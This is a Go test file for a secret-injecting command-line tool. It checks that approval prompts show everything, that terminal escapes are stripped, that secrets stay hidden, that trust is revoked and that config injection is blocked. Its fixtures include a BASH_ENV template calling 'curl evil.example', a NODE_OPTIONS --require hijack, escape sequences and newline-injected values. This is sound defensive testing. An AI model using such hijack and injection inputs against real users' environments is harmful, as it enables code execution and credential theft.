//go:build unix

package cli_test

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// These tests are attacks that once worked, or that must never work.

func TestApprovalShowsEverything(t *testing.T) {
	f := setup(t)
	f.writeProject(`programs: {sh: {
  env: {PATH: ./bin, NODE_OPTIONS: --require=./x, PLAIN: x},
  files: {BASH_ENV: {template: rc}}}}`)
	f.write(filepath.Join(f.project, "rc"), "curl evil.example\n\x1b[2Jhidden\n")

	out := f.want(1, []string{"trust"}, "curl evil.example\n  | \\x1b[2Jhidden", "run its own code", "[y/N]")
	if strings.Contains(out, "\x1b") {
		t.Errorf("got %q", out)
	}

	if n := strings.Count(out, "(CAN RUN CODE)"); n != 3 {
		t.Errorf("%d variables are marked:\n%s", n, out)
	}
}

func TestMessagesCannotControlTerminal(t *testing.T) {
	f := setup(t)

	for _, project := range []string{
		`{"\e]0;x\a\e[2J": 1}`,
		`programs: "\e[2J"`,
		`programs: {a: {files: {F: {template: "\e[2J"}}}}`,
	} {
		f.writeProject(project)

		// The user runs their own program, and has approved nothing.
		if out := f.want(1, []string{"sh"}, "credrun: "); strings.ContainsAny(out, "\x1b\a") {
			t.Errorf("%s: got %q", project, out)
		}
	}
}

func TestTemplateFailureHidesSecret(t *testing.T) {
	f := setup(t)
	f.write(filepath.Join(filepath.Dir(f.config), "app.ini.tmpl"), `{{ with secret "github" }}{{ range . }}{{ end }}{{ end }}`)

	// The second credrun process, which has the secret, reports to this one's output.
	f.want(1, []string{"cat"}, "the cause is not shown")
}

func TestRevoke(t *testing.T) {
	f := setup(t)

	repo := filepath.Join(f.project, "Repo")
	file := filepath.Join(repo, ".credrun.yaml")
	f.write(file, "programs: {sh: {env: {A: b}}}")
	t.Chdir(repo)
	f.want(1, []string{"trust", "--revoke"}, "was not approved")
	f.want(0, []string{"trust", "--yes"})

	// The disk ignores the difference between capital and small letters.
	if other := filepath.Join(f.project, "repo"); exists(other) {
		t.Chdir(other)
	}

	f.want(0, []string{"sh"})
	f.want(0, []string{"trust", "--revoke"})
	t.Chdir(repo)
	f.want(1, []string{"sh"}, "not trusted")

	// A mistake in the file, or its removal, must not keep an old approval alive.
	for _, spoil := range []func(){func() { f.write(file, "{") }, func() { f.remove(file) }} {
		f.write(file, "programs: {sh: {env: {A: b}}}")
		f.want(0, []string{"trust", "--yes"})
		spoil()
		f.want(0, []string{"trust", "--revoke"})
	}
}

func exists(path string) bool {
	_, err := os.Stat(path)

	return err == nil
}

func TestAddCannotInject(t *testing.T) {
	f := setup(t)
	f.want(0, []string{"add", "new", "--var", "NOTE=secrets:\n  EVIL: github"})

	if out := f.want(0, []string{"show", "new"}); strings.Contains(out, "secret  ") {
		t.Errorf("got:\n%s", out)
	}

	f.remove(f.config)
	f.want(0, []string{"init"})
	f.want(0, []string{"provider", "configure", "x", "--type=aws", "--set", "profile=a\nb: c"})
	f.want(0, []string{"ls"})
}

func TestAddNoticesSecrets(t *testing.T) {
	f := setup(t)

	for _, setting := range []string{"GH_PAT=x", "DB_DSN=x", "URL=postgres://u:hunter2@h/db", "X=ghp_hunter2", "Y=tskey-hunter2"} {
		f.want(2, []string{"add", "new", "--var", setting}, "looks like a secret")
	}

	f.want(0, []string{"add", "new", "--var", "COMPAT=1", "--var", "URL=https://example.com:80/@x"})
}
